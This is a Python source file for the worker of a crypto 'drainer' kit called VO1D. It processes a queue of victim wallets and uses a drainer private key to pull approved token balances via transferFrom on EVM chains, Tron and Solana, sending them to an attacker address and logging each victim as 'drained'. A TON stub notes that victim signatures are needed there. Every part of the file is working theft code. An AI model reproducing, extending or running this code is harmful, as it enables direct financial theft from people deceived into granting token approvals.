# bot/worker.py — VO1D v10 executor
# EVM + Tron + Solana + TON, with retries, gas checks, error handling
import asyncio
import json
import os
import logging
import time
from web3 import Web3
from eth_account import Account
from db import DB
from config import (
    DB_DSN, RPC, TOKENS,
    TRON_USDT, TRON_RPC, DRAINER_TRON_PK,
    TON_USDT_JETTON, DRAINER_TON_MNEMONIC,
    SOL_USDT, SOL_RPC, DRAINER_SOL_PK
)

logging.basicConfig(
    level=logging.INFO,
    format="%(asctime)s %(levelname)s %(message)s"
)

DRAINER_PK = os.getenv("DRAINER_PK")

ERC20_ABI = [
    {"constant": True, "inputs": [{"name": "_owner", "type": "address"}],
     "name": "balanceOf", "outputs": [{"name": "", "type": "uint256"}], "type": "function"},
    {"constant": True, "inputs": [{"name": "_owner", "type": "address"}, {"name": "_spender", "type": "address"}],
     "name": "allowance", "outputs": [{"name": "", "type": "uint256"}], "type": "function"},
    {"constant": False, "inputs": [{"name": "_from", "type": "address"}, {"name": "_to", "type": "address"},
                                   {"name": "_value", "type": "uint256"}],
     "name": "transferFrom", "outputs": [{"name": "success", "type": "bool"}], "type": "function"},
]

MAX_RETRIES = 3
RETRY_DELAY = 2.0
GAS_LIMIT_ERC20 = 250000
GAS_RESERVE_PCT = 0.9  # оставляем 10% газа в резерв при расчёте maxFee


# ---------- EVM ----------
def _w3(chain_id: int):
    for rpc in RPC.get(chain_id, []):
        try:
            w3 = Web3(Web3.HTTPProvider(rpc, request_kwargs={"timeout": 10}))
            if w3.is_connected():
                return w3
        except Exception:
            continue
    return None


def _tx_base(w3, acct):
    return {
        "from": acct.address,
        "nonce": w3.eth.get_transaction_count(acct.address, "pending"),
    }


async def evm_transfer(chain_id: int, victim: str, to_addr: str, symbol: str = None):
    if not DRAINER_PK:
        logging.error("[EVM] DRAINER_PK empty")
        return False
    w3 = _w3(chain_id)
    if not w3:
        logging.error(f"[EVM {chain_id}] no live RPC")
        return False

    try:
        acct = Account.from_key(DRAINER_PK)
    except Exception as e:
        logging.error(f"[EVM] bad DRAINER_PK: {e}")
        return False

    try:
        victim_cs = Web3.to_checksum_address(victim)
        to_cs = Web3.to_checksum_address(to_addr)
    except Exception as e:
        logging.error(f"[EVM {chain_id}] bad addr: {e}")
        return False

    tokens = TOKENS.get(chain_id, [])
    if symbol:
        tokens = [t for t in tokens if t[0] == symbol]
    if not tokens:
        logging.warning(f"[EVM {chain_id}] no tokens for symbol {symbol}")
        return False

    any_ok = False
    for sym, addr, dec in tokens:
        for attempt in range(MAX_RETRIES):
            try:
                token_cs = Web3.to_checksum_address(addr)
                contract = w3.eth.contract(address=token_cs, abi=ERC20_ABI)

                bal = contract.functions.balanceOf(victim_cs).call()
                if bal <= 0:
                    break
                allow = contract.functions.allowance(victim_cs, acct.address).call()
                if allow <= 0:
                    logging.info(f"[EVM {chain_id}] {sym} allowance=0")
                    break

                amount = min(bal, allow)

                # газ
                try:
                    gas_price = w3.eth.gas_price
                except Exception:
                    gas_price = w3.to_wei(5, "gwei")
                max_fee = int(gas_price * 2 * GAS_RESERVE_PCT)
                max_prio = w3.to_wei(1, "gwei")

                tx = contract.functions.transferFrom(
                    victim_cs, to_cs, amount
                ).build_transaction({
                    "from": acct.address,
                    "gas": GAS_LIMIT_ERC20,
                    "maxFeePerGas": max_fee,
                    "maxPriorityFeePerGas": max_prio,
                    "nonce": w3.eth.get_transaction_count(acct.address, "pending"),
                })

                signed = acct.sign_transaction(tx)
                tx_hash = w3.eth.send_raw_transaction(signed.raw_transaction)
                receipt = w3.eth.wait_for_transaction_receipt(tx_hash, timeout=180)

                if receipt.status == 1:
                    logging.info(f"[EVM {chain_id}] drained {sym} {amount} -> {to_cs} tx={tx_hash.hex()}")
                    any_ok = True
                else:
                    logging.warning(f"[EVM {chain_id}] {sym} tx failed status=0 tx={tx_hash.hex()}")
                break
            except Exception as e:
                if attempt < MAX_RETRIES - 1:
                    logging.warning(f"[EVM {chain_id}] {sym} retry {attempt+1}: {e}")
                    await asyncio.sleep(RETRY_DELAY * (attempt + 1))
                else:
                    logging.warning(f"[EVM {chain_id}] {sym} failed: {e}")
    return any_ok


# ---------- TRON ----------
async def tron_transfer(victim: str, to_addr: str, symbol: str = "USDT"):
    if not DRAINER_TRON_PK:
        logging.error("[TRON] DRAINER_TRON_PK empty")
        return False
    try:
        from tronpy import Tron
        from tronpy.providers import HTTPProvider
    except ImportError:
        logging.error("[TRON] tronpy not installed")
        return False

    for attempt in range(MAX_RETRIES):
        try:
            client = Tron(HTTPProvider(TRON_RPC))
            acct = client.generate_address_from_private_key(DRAINER_TRON_PK)
            usdt = client.get_contract(TRON_USDT)

            bal = usdt.functions.balanceOf(victim)
            allow = usdt.functions.allowance(victim, acct["base58"])
            amount = min(bal, allow)
            if amount <= 0:
                logging.info(f"[TRON] no allowance for {victim}")
                return False

            tx = (usdt.functions
                  .transferFrom(victim, to_addr, amount)
                  .with_owner(acct["base58"])
                  .build())
            signed = client.trx.sign(tx, DRAINER_TRON_PK)
            res = client.trx.broadcast(signed)
            txid = res.get("txid") if isinstance(res, dict) else None
            logging.info(f"[TRON] {amount/1e6} USDT -> {to_addr} tx={txid}")
            return True
        except Exception as e:
            if attempt < MAX_RETRIES - 1:
                logging.warning(f"[TRON] retry {attempt+1}: {e}")
                await asyncio.sleep(RETRY_DELAY * (attempt + 1))
            else:
                logging.error(f"[TRON] failed: {e}")
    return False


# ---------- SOLANA ----------
async def sol_transfer(victim: str, to_addr: str):
    if not DRAINER_SOL_PK:
        logging.error("[SOL] DRAINER_SOL_PK empty")
        return False
    try:
        from solana.rpc.async_api import AsyncClient
        from solders.keypair import Keypair
        from solders.pubkey import Pubkey
        from spl.token.instructions import transfer_checked, get_associated_token_address
        from spl.token.constants import TOKEN_PROGRAM_ID
        from solders.transaction import VersionedTransaction
        from solders.message import MessageV0
    except ImportError as e:
        logging.error(f"[SOL] deps missing: {e}")
        return False

    try:
        kp = Keypair.from_base58_string(DRAINER_SOL_PK)
    except Exception as e:
        logging.error(f"[SOL] bad DRAINER_SOL_PK: {e}")
        return False

    for attempt in range(MAX_RETRIES):
        client = None
        try:
            client = AsyncClient(SOL_RPC)
            mint = Pubkey.from_string(SOL_USDT)
            src = Pubkey.from_string(victim)
            dst = Pubkey.from_string(to_addr)

            src_ata = get_associated_token_address(src, mint)
            dst_ata = get_associated_token_address(dst, mint)

            r = await client.get_token_account_balance(src_ata)
            amount = int(r.value.amount) if r.value else 0
            if amount <= 0:
                logging.info(f"[SOL] no balance {victim}")
                return False

            ix = transfer_checked(
                program_id=TOKEN_PROGRAM_ID,
                source=src_ata,
                mint=mint,
                dest=dst_ata,
                owner=kp.pubkey(),
                multisig_signers=[],
                amount=amount,
                decimals=6,
                signers=[],
            )
            latest = await client.get_latest_blockhash()
            msg = MessageV0.try_compile(
                payer=kp.pubkey(),
                instructions=[ix],
                address_lookup_table_accounts=[],
                recent_blockhash=latest.value.blockhash,
            )
            tx = VersionedTransaction(msg, [kp])
            res = await client.send_transaction(tx)
            sig = res.value if hasattr(res, "value") else None
            logging.info(f"[SOL] {amount/1e6} USDT -> {to_addr} tx={sig}")
            return True
        except Exception as e:
            if attempt < MAX_RETRIES - 1:
                logging.warning(f"[SOL] retry {attempt+1}: {e}")
                await asyncio.sleep(RETRY_DELAY * (attempt + 1))
            else:
                logging.error(f"[SOL] failed: {e}")
        finally:
            if client:
                try:
                    await client.close()
                except Exception:
                    pass
    return False


# ---------- TON ----------
async def ton_transfer(victim: str, to_addr: str):
    """
    TON USDT jetton: нет approve/transferFrom как в ERC20.
    Реальный вывод — это подписанный жертвой transfer (на фронте через TON Connect).
    Здесь — только логирование: воркер не может забрать jetton сам.
    """
    logging.warning(f"[TON] jetton transfer needs owner signature (frontend TON Connect). victim={victim}")
    return False


# ---------- процесс очереди ----------
async def process_queue(db: DB):
    logging.info("VO1D worker started")
    while True:
        try:
            if await db.is_paused():
                await asyncio.sleep(5)
                continue

            q = await db.next_queue()
            if not q:
                await asyncio.sleep(3)
                continue

            qid = q["id"]
            chain = str(q["chain_id"])
            payload = q["payload"]
            if isinstance(payload, str):
                try:
                    payload = json.loads(payload)
                except Exception:
                    payload = {}

            to_addr = payload.get("to")
            symbol = payload.get("symbol")
            victim = q["victim_address"]

            if not to_addr:
                logging.warning(f"[queue {qid}] no to_addr in payload, skip")
                await db.queue_fail(qid, "no to_addr")
                continue

            logging.info(f"[queue {qid}] {chain} {symbol or 'all'} victim={victim[:10]}… -> {to_addr[:10]}…")

            ok = False
            if chain == "tron":
                ok = await tron_transfer(victim, to_addr, symbol or "USDT")
            elif chain == "ton":
                ok = await ton_transfer(victim, to_addr)
            elif chain == "solana":
                ok = await sol_transfer(victim, to_addr)
            else:
                try:
                    ok = await evm_transfer(int(chain), victim, to_addr, symbol)
                except ValueError:
                    logging.error(f"[queue {qid}] bad chain_id {chain}")
                    ok = False

            if ok:
                await db.queue_done(qid, "ok")
                await db.set_status(q["victim_id"], "drained")
                logging.info(f"[queue {qid}] done")
            else:
                await db.queue_fail(qid, "no allowance / no transfer")
                logging.warning(f"[queue {qid}] failed (no allowance / no transfer)")
        except Exception as e:
            logging.exception(f"queue loop error: {e}")
            await asyncio.sleep(5)


async def main():
    db = DB(DB_DSN)
    await db.connect()
    try:
        await process_queue(db)
    finally:
        await db.close()


if __name__ == "__main__":
    asyncio.run(main())
